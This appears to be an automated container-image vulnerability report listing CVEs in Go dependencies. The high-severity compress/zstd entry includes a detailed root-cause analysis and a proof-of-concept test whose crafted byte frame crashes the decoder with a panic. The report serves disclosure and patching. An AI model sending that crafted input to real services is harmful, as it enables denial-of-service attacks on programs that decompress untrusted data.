---
hide_table_of_contents: true
---

<table>
<tr><td>digest</td><td><code>sha256:8496e3d6f7020c63f3b3e0db18d7e1faecb2aa40ddcdef0b35c3d71ba1c3fd5f</code></td><tr><tr><td>vulnerabilities</td><td><img alt="critical: 0" src="https://img.shields.io/badge/critical-0-lightgrey"/> <img alt="high: 1" src="https://img.shields.io/badge/high-1-e25d68"/> <img alt="medium: 2" src="https://img.shields.io/badge/medium-2-fbb552"/> <img alt="low: 1" src="https://img.shields.io/badge/low-1-fce1a9"/> <img alt="unspecified: 9" src="https://img.shields.io/badge/unspecified-9-lightgrey"/></td></tr>
<tr><td>platform</td><td>linux/amd64</td></tr>
<tr><td>size</td><td>666 MB</td></tr>
<tr><td>packages</td><td>204</td></tr>
</table>
</details></table>
</details>

<table>
<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 1" src="https://img.shields.io/badge/H-1-e25d68"/> <img alt="medium: 0" src="https://img.shields.io/badge/M-0-lightgrey"/> <img alt="low: 0" src="https://img.shields.io/badge/L-0-lightgrey"/> <!-- unspecified: 0 --><strong>github.com/klauspost/compress</strong> <code>1.18.7</code> (golang)</summary>

<small><code>pkg:golang/github.com/klauspost/compress@1.18.7</code></small><br/>
<a href="https://scout.docker.com/v/CVE-2026-116591?s=github&n=compress&ns=github.com%2Fklauspost&t=golang&vr=%3C1.20.2"><img alt="high 8.7: CVE--2026--116591" src="https://img.shields.io/badge/CVE--2026--116591-lightgrey?label=high%208.7&labelColor=e25d68"/></a> <i>Integer Overflow or Wraparound</i>

<table>
<tr><td>Affected range</td><td><code>&lt;1.20.2</code></td></tr>
<tr><td>Fixed version</td><td><code>1.20.2</code></td></tr>
<tr><td>CVSS Score</td><td><code>8.7</code></td></tr>
<tr><td>CVSS Vector</td><td><code>CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.530%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>46th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

### Summary

A crafted ~27 KB two-block zstd frame makes DecodeAll and the streaming decoder panic with an out-of-range slice index instead of returning a decode error. The same bytes decode fine with the reference zstd. Any program that decompresses untrusted zstd input can be crashed by it. Reproduced on v1.20.0 and v1.20.1.

Released in https://github.com/klauspost/compress/releases/tag/v1.20.2

### Details

 The panic is in the FSE decoder that `huff0.ReadTable` uses to read a block's Huffman-weight table. Three conditions have to hold at once, and the crafted frame arranges all three.

  **1. A count that doesn't fit is accepted.** `readNCount` permits a tableLog up to 15 ([`tablelogAbsoluteMax`](https://github.com/klauspost/compress/blob/v1.20.0/fse/decompress.go#L9), checked at [`fse/decompress.go:54`](https://github.com/klauspost/compress/blob/v1.20.0/fse/decompress.go#L54)), so a symbol's normalized count can reach 32768 (2^15). The count is stored in an `int16` at [`fse/decompress.go:126`](https://github.com/klauspost/compress/blob/v1.20.0/fse/decompress.go#L126), where 32768 wraps to −32768. The validation only looks at the `int32` running totals (`remaining` and `gotTotal`), which still match, so the bad value passes. The crafted second block produces `norm = [0, -32768]`, `symbolLen = 2`.

  **2. The decode table is built empty, with no error.** In `buildDtable`, −32768 isn't the −1 that flags a low-probability symbol, so it skips that branch, and the spread loop [`for i := 0; i < int(v); i++`](https://github.com/klauspost/compress/blob/v1.20.0/fse/decompress.go#L221) runs zero times for a negative `v`. `position` never advances, so the [`position != 0`](https://github.com/klauspost/compress/blob/v1.20.0/fse/decompress.go#L230) guard passes as well.

  **3. Stale state from the previous block is reused.** `huff0` shares one `fse.Scratch` across both blocks, and [`allocDtable`](https://github.com/klauspost/compress/blob/v1.20.0/fse/decompress.go#L173-L189) reuses `decTable` and `ct.stateTable` without clearing them. So the table is rebuilt on top of block 1's symbols and `symbolNext` values. Many cells end up with `nbBits == 0`, because the leftover `nextState` is ≥ 32768.

  At decode time, every symbol's count is below `largeLimit`, so `zeroBits` stays false and `decompress` takes the [`nextFast`](https://github.com/klauspost/compress/blob/v1.20.0/fse/decompress.go#L371) path. On a cell with `nbBits == 0`, [`getBitsFast(0)`](https://github.com/klauspost/compress/blob/v1.20.0/fse/bitreader.go#L58-L63) shifts by `(64-0)&63 == 0` and returns the low 16 bits of the whole register instead of 0. The state runs past the end of the table, and [`d.dt[d.state]`](https://github.com/klauspost/compress/blob/v1.20.0/fse/decompress.go#L372) panics:

  ```
  panic: runtime error: index out of range [33077] with length 32768
  ```

  Both blocks are needed. With a fresh `Scratch`, every cell would be symbol 0 with `symbolNext 0`, `highBits(0)` would underflow, `newState` would reach 32768, and the [`newState >= tableSize`](https://github.com/klauspost/compress/blob/v1.20.0/fse/decompress.go#L246) guard would return an error. Block 1's leftover state is what carries the malformed table past that guard.

  The underlying bug is the `int16` storage combined with a tableLog allowed to reach 15. The C reference uses `short` too, but caps the FSE tableLog at 12 and the Huffman-weight tableLog at 6, so the count never wraps. `huff0.ReadTable` doesn't enforce that 6-bit bound.

  A fix: reject a count of `1<<15` (or `nbBits > 14`) in `readNCount`, and enforce the weight-table tableLog in `huff0`. Clearing the reused table would also turn the panic into an error.


### Proof of concept

Run the following repro:

```
package compression

import (
	"bytes"
	"slices"
	"testing"

	"github.com/klauspost/compress/zstd"
	"github.com/stretchr/testify/require"
)

func TestDecodeAll(t *testing.T) {
	// zstdFSEPanic is a crafted two-block zstd frame that makes
	// github.com/klauspost/compress (v1.20.0 and v1.20.1) panic with an
	// out-of-range index in fse.nextFast rather than returning an error. Cross-block
	// FSE table-state carryover lets the second block's malformed Huffman-weight
	// table pass the decoder's guard and overflow the decode table.
	zstdFSEPanic := slices.Concat(
		[]byte{0x28, 0xb5, 0x2f, 0xfd, 0x00, 0x38, 0x74, 0x06, 0x00, 0x42, 0xb8, 0x32, 0x0d, 0x1a, 0x00, 0x00, 0x00, 0x90, 0xaf, 0xfa, 0xff, 0x03, 0x00, 0x80, 0xff, 0x7f},
		bytes.Repeat([]byte{0xa5, 0x94, 0x52, 0x4a, 0x29}, 37),
		[]byte{0xa5, 0x94, 0x12, 0x00, 0xad, 0x56, 0x03, 0xee, 0xff, 0xdf, 0xb3, 0x1a, 0x1c, 0x1a, 0x00, 0xe0, 0xff, 0x1f, 0x0f, 0xb1, 0x9c, 0x5a, 0xcf, 0x4d, 0xe4, 0x1d, 0x7b, 0xab, 0x99, 0x5e, 0x01, 0x51, 0xa4, 0x73, 0xd8, 0xb1, 0xf3, 0x39, 0x4b, 0x67, 0xf6, 0xab, 0x1a, 0xab, 0x1a, 0xab, 0x1a},
		bytes.Repeat([]byte{0x8c, 0x31, 0xc6, 0x18, 0x63}, 1365),
		[]byte{0x8c, 0x31},
		bytes.Repeat([]byte{0x63, 0x8c, 0x31, 0xc6, 0x18}, 1365),
		[]byte{0x63, 0x2c},
		bytes.Repeat([]byte{0x31, 0xc6, 0x18, 0x63, 0x8c}, 1365),
		[]byte{0x31, 0x46},
		bytes.Repeat([]byte{0x31, 0xc6, 0x18, 0x63, 0x8c}, 1365),
		[]byte{0x31, 0x06, 0x00},
	)

	decoder, err := zstd.NewReader(nil)
	require.NoError(t, err)

	dst := make([]byte, 100*1024)
	_, err = decoder.DecodeAll(zstdFSEPanic, dst)
	require.NoError(t, err)
}
```

Outputs:
```
panic: runtime error: index out of range [33077] with length 32768 [recovered, repanicked]

goroutine 36 [running]:
testing.tRunner.func1.2({0x100c2b7c0, 0x2472599b62a0})
	/Users/joshua.kim/golang/pkg/mod/golang.org/toolchain@<!-- -->v0.0.1-go1.26.8.darwin-arm64/src/testing/testing.go:1974 +0x1a0
testing.tRunner.func1()
	/Users/joshua.kim/golang/pkg/mod/golang.org/toolchain@<!-- -->v0.0.1-go1.26.8.darwin-arm64/src/testing/testing.go:1977 +0x318
panic({0x100c2b7c0?, 0x2472599b62a0?})
	/Users/joshua.kim/golang/pkg/mod/golang.org/toolchain@<!-- -->v0.0.1-go1.26.8.darwin-arm64/src/runtime/panic.go:860 +0x12c
github.com/klauspost/compress/fse.(*decoder).nextFast(...)
	/Users/joshua.kim/golang/pkg/mod/github.com/klauspost/compress@<!-- -->v1.20.0/fse/decompress.go:372
github.com/klauspost/compress/fse.(*Scratch).decompress(0x247259981008)
	/Users/joshua.kim/golang/pkg/mod/github.com/klauspost/compress@<!-- -->v1.20.0/fse/decompress.go:280 +0xa08
github.com/klauspost/compress/fse.Decompress({0x247259ab60e0?, 0x0?, 0x0?}, 0x1007c839c?)
	/Users/joshua.kim/golang/pkg/mod/github.com/klauspost/compress@<!-- -->v1.20.0/fse/decompress.go:33 +0x64
github.com/klauspost/compress/huff0.ReadTable({0x247259ab60df, 0x6acf, 0x6f21}, 0x1007899f8?)
	/Users/joshua.kim/golang/pkg/mod/github.com/klauspost/compress@<!-- -->v1.20.0/huff0/decompress.go:61 +0x130
github.com/klauspost/compress/zstd.(*blockDec).decodeLiterals(0x247259aa42d0, {0x247259ab60da?, 0x19384?, 0x20000?}, 0x247259a9a958)
	/Users/joshua.kim/golang/pkg/mod/github.com/klauspost/compress@<!-- -->v1.20.0/zstd/blockdec.go:446 +0x550
github.com/klauspost/compress/zstd.(*blockDec).decodeCompressed(0x247259aa42d0, 0x247259a9a958)
	/Users/joshua.kim/golang/pkg/mod/github.com/klauspost/compress@<!-- -->v1.20.0/zstd/blockdec.go:480 +0x34
github.com/klauspost/compress/zstd.(*blockDec).decodeBuf(0x247259aa42d0, 0x247259a9a958)
	/Users/joshua.kim/golang/pkg/mod/github.com/klauspost/compress@<!-- -->v1.20.0/zstd/blockdec.go:256 +0x20c
github.com/klauspost/compress/zstd.(*frameDec).runDecoder(0x247259a9a908, {0x247259ac6000?, 0x19000, 0x129ca3800?}, 0x247259aa42d0)
	/Users/joshua.kim/golang/pkg/mod/github.com/klauspost/compress@<!-- -->v1.20.0/zstd/framedec.go:371 +0x170
github.com/klauspost/compress/zstd.(*Decoder).DecodeAll(0x247259aa41e0, {0x247259ab6000, 0x6baf, 0x7000}, {0x247259ac6000, 0x19000, 0x19000})
	/Users/joshua.kim/golang/pkg/mod/github.com/klauspost/compress@<!-- -->v1.20.0/zstd/decoder.go:395 +0x410
github.com/ava-labs/avalanchego/utils/compression.TestDecodeAll(0x247259a9a6c8)
	/Users/joshua.kim/workspace/avalanchego/utils/compression/zstd_fse_panic_test.go:40 +0x498
testing.tRunner(0x247259a9a6c8, 0x100c4ae80)
	/Users/joshua.kim/golang/pkg/mod/golang.org/toolchain@<!-- -->v0.0.1-go1.26.8.darwin-arm64/src/testing/testing.go:2036 +0xc4
created by testing.(*T).Run in goroutine 1
	/Users/joshua.kim/golang/pkg/mod/golang.org/toolchain@<!-- -->v0.0.1-go1.26.8.darwin-arm64/src/testing/testing.go:2101 +0x3a8
```

### Impact

This is a panic that callers cannot guard against with error handling. This should be a DOS for most users.

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 0" src="https://img.shields.io/badge/H-0-lightgrey"/> <img alt="medium: 1" src="https://img.shields.io/badge/M-1-fbb552"/> <img alt="low: 0" src="https://img.shields.io/badge/L-0-lightgrey"/> <img alt="unspecified: 6" src="https://img.shields.io/badge/U-6-lightgrey"/><strong>stdlib</strong> <code>1.27.3</code> (golang)</summary>

<small><code>pkg:golang/stdlib@1.27.3</code></small><br/>
<a href="https://scout.docker.com/v/CVE-2026-97054?s=golang&n=stdlib&t=golang&vr=%3E%3D1.27.0-0%2C%3C1.27.4"><img alt="medium : CVE--2026--97054" src="https://img.shields.io/badge/CVE--2026--97054-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>=1.27.0-0<br/><1.27.4</code></td></tr>
<tr><td>Fixed version</td><td><code>1.27.4</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.479%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>43rd percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

For HTTP/1 servers, when MaxBytesReader's limit is exceeded, "Connection: close" header is automatically set without synchronization, which might race with another header being set explicitly in the server handler. As a result, an HTTP/1 server that utilizes MaxBytesReader or MaxBytesHandler can crash due to runtime panic if its handler reads the request body concurrently with writing the response header.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97053?s=golang&n=stdlib&t=golang&vr=%3E%3D1.27.0-0%2C%3C1.27.5"><img alt="unspecified : CVE--2026--97053" src="https://img.shields.io/badge/CVE--2026--97053-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>>=1.27.0-0<br/><1.27.5</code></td></tr>
<tr><td>Fixed version</td><td><code>1.27.5</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.377%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>34th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Under certain circumstances, an HTTPS proxy could observe the content of HTTPS requests sent by a net/http client. If the client is configured to use an https:// proxy, and the client sends an unencrypted HTTP request to some target host via the proxy, the encrypted connection to the proxy was improperly placed in the client connection pool under the address of the target host. A subsequent encrypted HTTPS request to that target would then be sent directly to the proxy.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97050?s=golang&n=stdlib&t=golang&vr=%3E%3D1.25.0-0%2C%3C1.27.5"><img alt="unspecified : CVE--2026--97050" src="https://img.shields.io/badge/CVE--2026--97050-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>>=1.25.0-0<br/><1.27.5</code></td></tr>
<tr><td>Fixed version</td><td><code>1.27.5</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.387%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>35th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

When using the ReportErrorsWithLegacySemantics(true) option (always set by encoding/json, off by default in encoding/json/v2), a malicious input could cause decoding to construct a large number of error values, leading to CPU and/or memory consumption disproportionate to the input size.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97049?s=golang&n=stdlib&t=golang&vr=%3E%3D1.27.0-0%2C%3C1.27.5"><img alt="unspecified : CVE--2026--97049" src="https://img.shields.io/badge/CVE--2026--97049-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>>=1.27.0-0<br/><1.27.5</code></td></tr>
<tr><td>Fixed version</td><td><code>1.27.5</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.387%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>35th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

A Content-Disposition header containing a small field and/or file name in a long header value (filled with spaces or other parameters) pinned the entire header in memory while only counting the field and file name against parsing limits.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97048?s=golang&n=stdlib&t=golang&vr=%3E%3D1.27.0-0%2C%3C1.27.5"><img alt="unspecified : CVE--2026--97048" src="https://img.shields.io/badge/CVE--2026--97048-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>>=1.27.0-0<br/><1.27.5</code></td></tr>
<tr><td>Fixed version</td><td><code>1.27.5</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.387%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>35th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

A maliciously-crafted Content-Type or Content-Disposition header could cause excessive allocations in parsing, by including large numbers of unused RFC 2231 continuation parameters. This affects net/http.Request form parsing, net/http/httputil.ReverseProxy, and mime/multipart.Reader.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97047?s=golang&n=stdlib&t=golang&vr=%3E%3D1.27.0-0%2C%3C1.27.5"><img alt="unspecified : CVE--2026--97047" src="https://img.shields.io/badge/CVE--2026--97047-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>>=1.27.0-0<br/><1.27.5</code></td></tr>
<tr><td>Fixed version</td><td><code>1.27.5</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.398%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>36th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

A malicious backend returning a very large number of trailers could cause excessive consumption in ReverseProxy, due to inefficient trailer deduplication in the net/http server. The server now handles deduplication of large numbers of trailers more efficiently.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97044?s=golang&n=stdlib&t=golang&vr=%3E%3D1.27.0-0%2C%3C1.27.5"><img alt="unspecified : CVE--2026--97044" src="https://img.shields.io/badge/CVE--2026--97044-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>>=1.27.0-0<br/><1.27.5</code></td></tr>
<tr><td>Fixed version</td><td><code>1.27.5</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.398%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>36th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Conversion of Unicode hostnames to ASCII did not limit the maximum size of DNS labels, resulting in potential excessive CPU consumption while processing a long, invalid hostname. IDNA processing now checks the length of labels for validity before conversion.

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 0" src="https://img.shields.io/badge/H-0-lightgrey"/> <img alt="medium: 1" src="https://img.shields.io/badge/M-1-fbb552"/> <img alt="low: 0" src="https://img.shields.io/badge/L-0-lightgrey"/> <!-- unspecified: 0 --><strong>go.mongodb.org/mongo-driver</strong> <code>1.17.3</code> (golang)</summary>

<small><code>pkg:golang/go.mongodb.org/mongo-driver@1.17.3</code></small><br/>
<a href="https://scout.docker.com/v/CVE-2026-2303?s=github&n=mongo-driver&ns=go.mongodb.org&t=golang&vr=%3C1.17.7"><img alt="medium 6.9: CVE--2026--2303" src="https://img.shields.io/badge/CVE--2026--2303-lightgrey?label=medium%206.9&labelColor=fbb552"/></a> <i>Permissive List of Allowed Inputs</i>

<table>
<tr><td>Affected range</td><td><code>&lt;1.17.7</code></td></tr>
<tr><td>Fixed version</td><td><code>1.17.7</code></td></tr>
<tr><td>CVSS Score</td><td><code>6.9</code></td></tr>
<tr><td>CVSS Vector</td><td><code>CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:P/VC:N/VI:H/VA:N/SC:N/SI:N/SA:N</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.314%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>26th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

The mongo-go-driver repository contains CGo bindings for GSSAPI (Kerberos) authentication on Linux and macOS. The C wrapper implementation contains a heap out-of-bounds read vulnerability due to incorrect assumptions about string termination in the GSSAPI standard. Since GSSAPI buffers are not guaranteed to be null-terminated or have extra padding, this results in reading one byte past the allocated heap buffer.

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 0" src="https://img.shields.io/badge/H-0-lightgrey"/> <img alt="medium: 0" src="https://img.shields.io/badge/M-0-lightgrey"/> <img alt="low: 1" src="https://img.shields.io/badge/L-1-fce1a9"/> <!-- unspecified: 0 --><strong>golang.org/x/sys</strong> <code>0.33.0</code> (golang)</summary>

<small><code>pkg:golang/golang.org/x/sys@0.33.0</code></small><br/>
<a href="https://scout.docker.com/v/CVE-2026-39824?s=golang&n=sys&ns=golang.org%2Fx&t=golang&vr=%3C0.44.0"><img alt="low : CVE--2026--39824" src="https://img.shields.io/badge/CVE--2026--39824-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;0.44.0</code></td></tr>
<tr><td>Fixed version</td><td><code>0.44.0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.148%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>4th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

NewNTUnicodeString does not check for string length overflow. When provided with a string that overflows the maximum size of a NTUnicodeString (a 16-bit number of bytes), it returns a truncated string rather than an error.

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 0" src="https://img.shields.io/badge/H-0-lightgrey"/> <img alt="medium: 0" src="https://img.shields.io/badge/M-0-lightgrey"/> <img alt="low: 0" src="https://img.shields.io/badge/L-0-lightgrey"/> <img alt="unspecified: 2" src="https://img.shields.io/badge/U-2-lightgrey"/><strong>golang.org/x/net</strong> <code>0.62.0</code> (golang)</summary>

<small><code>pkg:golang/golang.org/x/net@0.62.0</code></small><br/>
<a href="https://scout.docker.com/v/CVE-2026-97047?s=golang&n=net&ns=golang.org%2Fx&t=golang&vr=%3C0.64.0"><img alt="unspecified : CVE--2026--97047" src="https://img.shields.io/badge/CVE--2026--97047-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;0.64.0</code></td></tr>
<tr><td>Fixed version</td><td><code>0.64.0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.398%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>36th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

A malicious backend returning a very large number of trailers could cause excessive consumption in ReverseProxy, due to inefficient trailer deduplication in the net/http server. The server now handles deduplication of large numbers of trailers more efficiently.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97044?s=golang&n=net&ns=golang.org%2Fx&t=golang&vr=%3C0.64.0"><img alt="unspecified : CVE--2026--97044" src="https://img.shields.io/badge/CVE--2026--97044-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;0.64.0</code></td></tr>
<tr><td>Fixed version</td><td><code>0.64.0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.398%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>36th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Conversion of Unicode hostnames to ASCII did not limit the maximum size of DNS labels, resulting in potential excessive CPU consumption while processing a long, invalid hostname. IDNA processing now checks the length of labels for validity before conversion.

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 0" src="https://img.shields.io/badge/H-0-lightgrey"/> <img alt="medium: 0" src="https://img.shields.io/badge/M-0-lightgrey"/> <img alt="low: 0" src="https://img.shields.io/badge/L-0-lightgrey"/> <img alt="unspecified: 1" src="https://img.shields.io/badge/U-1-lightgrey"/><strong>golang.org/x/crypto</strong> <code>0.58.0</code> (golang)</summary>

<small><code>pkg:golang/golang.org/x/crypto@0.58.0</code></small><br/>
<a href="https://scout.docker.com/v/GO-2026-5932?s=golang&n=crypto&ns=golang.org%2Fx&t=golang&vr=%3C0.58.1-0.20261009181718-2f1f834330b2"><img alt="unspecified : GO--2026--5932" src="https://img.shields.io/badge/GO--2026--5932-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;0.58.1-0.20261009181718-2f1f834330b2</code></td></tr>
<tr><td>Fixed version</td><td><code>0.58.1-0.20261009181718-2f1f834330b2</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

The golang.org/x/crypto/openpgp package is unsafe by design, has numerous known security issues, is not maintained, and should not be used.

If you are required to interoperate with OpenPGP systems and need a maintained package, consider github.com/ProtonMail/go-crypto/openpgp which is a maintained fork that aims to be a drop-in replacement for this package.

</blockquote>
</details>
</details></td></tr>
</table>

